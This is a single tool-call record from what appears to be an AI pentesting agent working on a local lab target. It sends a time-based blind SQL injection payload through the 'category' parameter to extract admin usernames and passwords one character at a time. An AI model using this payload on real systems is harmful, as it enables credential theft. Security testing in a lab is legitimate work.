# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 第7字符已确认为j(106)，继续提取第8字符

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e96","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),8,1))\u003e96,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"第7字符已确认为j(106)，继续提取第8字符","identifier":"sqli_time_blind_char8_probe","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

